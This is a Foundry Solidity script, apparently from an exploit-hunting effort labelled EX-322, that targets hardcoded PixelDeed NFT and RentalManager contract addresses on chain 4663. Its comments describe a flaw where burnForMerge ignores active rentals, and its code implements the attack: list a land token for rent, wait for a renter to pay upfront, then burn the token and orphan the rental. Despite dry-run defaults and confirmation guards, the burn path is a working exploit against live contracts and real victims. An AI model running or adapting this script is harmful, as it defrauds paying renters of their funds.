// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Script, console2} from "forge-std/Script.sol";

interface IPixeldeedNFT {
    function ownerOf(uint256) external view returns (address);
    function positionOf(uint256) external view returns (uint16, uint16, uint16, uint16, address);
    function burnForMerge(uint256) external;
}
interface IRentalManager {
    function listingOf(uint256) external view returns (uint256, uint32, uint32, bool);
    function rentalOf(uint256) external view returns (address, uint64);
    function userOf(uint256) external view returns (address);
    function listForRent(uint256, uint256, uint32, uint32) external;
}

/// @notice NO-GO (victim-dependent) guarded script for EX-322.
/// BUG: PixeldeedNFT.burnForMerge does not check RentalManager.userOf, so a token owner
/// can burn a token after a renter paid upfront rent (rental record orphaned; land can be
/// re-minted free from a fresh address in PublicPhase).
///
/// This script NEVER manufactures a victim. Default dry-run uses dummy key 1 and only
/// prints the on-chain state/blocker. Broadcast requires CONFIRM_BROADCAST=YES +
/// PRIVATE_KEY and either ACTION=list (owner lists) or ACTION=burn (only allowed when an
/// active paid rental already exists, i.e. userOf(tokenId) != address(0)).
contract PixelDeedRentalBurn is Script {
    address constant NFT = 0x36211456E0bAbB51D4Fb5359d0ad71fC79F9C810;
    address constant RENTAL = 0xF26Be69a711953bD2bee19B95Fd24aEA0C5603f7;
    bytes32 constant EXPECTED_NFT_CODEHASH = 0x96a216e532f86ef6abdcfb324cc205fcbefe5f7e29f68185c08d49d6c8930571;
    bytes32 constant EXPECTED_RENTAL_CODEHASH = 0xcfd788fd4b255653a89e4ca4b2f9c06e7b1f7f75ec6a09d8f00584db98b766db;

    function run() external {
        require(block.chainid == 4663, "wrong chain: Robinhood Chain (4663) required");
        require(NFT.codehash == EXPECTED_NFT_CODEHASH, "NFT codehash changed");
        require(RENTAL.codehash == EXPECTED_RENTAL_CODEHASH, "RentalManager codehash changed");

        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES"));
        uint256 pk = 1;
        if (confirmed) {
            pk = vm.envUint("PRIVATE_KEY");
        } else {
            vm.deal(vm.addr(pk), 1 ether);
        }
        address sender = vm.addr(pk);
        uint256 tokenId = vm.envOr("TOKEN_ID", uint256(1));
        uint256 pricePerDay = vm.envOr("PRICE_PER_DAY_WEI", uint256(0.01 ether));
        uint32 minDays = uint32(vm.envOr("MIN_DAYS", uint256(1)));
        uint32 maxDays = uint32(vm.envOr("MAX_DAYS", uint256(30)));
        string memory action = vm.envOr("ACTION", string("list"));

        IPixeldeedNFT nft = IPixeldeedNFT(NFT);
        IRentalManager rental = IRentalManager(RENTAL);

        address owner = nft.ownerOf(tokenId);
        address renter = rental.userOf(tokenId);
        (uint256 listedPrice, uint32 lmin, uint32 lmax, bool listedActive) = rental.listingOf(tokenId);

        console2.log("chainid", block.chainid);
        console2.log("sender", sender);
        console2.log("tokenId", tokenId);
        console2.log("ownerOf", owner);
        console2.log("userOf (active renter)", renter);
        console2.log("listingActive", listedActive);
        console2.log("listedPricePerDay", listedPrice);
        console2.log("minDays", lmin);
        console2.log("maxDays", lmax);
        console2.log("confirmed broadcast", confirmed ? 1 : 0);

        if (owner != sender) {
            console2.log("NO-GO BLOCKER: sender is not token owner. Cannot force a victim to rent; no protocol funds.");
            return; // no broadcast
        }
        if (confirmed && keccak256(bytes(action)) == keccak256(bytes("burn"))) {
            require(renter != address(0), "NO-GO: active paid rental required (victim must rent first)");
        }
        if (confirmed && keccak256(bytes(action)) == keccak256(bytes("list"))) {
            require(pricePerDay > 0 && minDays > 0 && minDays <= maxDays, "bad listing params");
        }

        vm.startBroadcast(pk);
        if (keccak256(bytes(action)) == keccak256(bytes("list"))) {
            if (!listedActive || listedPrice != pricePerDay || lmin != minDays || lmax != maxDays) {
                rental.listForRent(tokenId, pricePerDay, minDays, maxDays);
            }
        } else if (keccak256(bytes(action)) == keccak256(bytes("burn"))) {
            require(rental.userOf(tokenId) != address(0), "no active paid rental (victim required)");
            nft.burnForMerge(tokenId);
        } else {
            revert("ACTION must be list or burn");
        }
        vm.stopBroadcast();
        console2.log("action executed", action);
    }
}
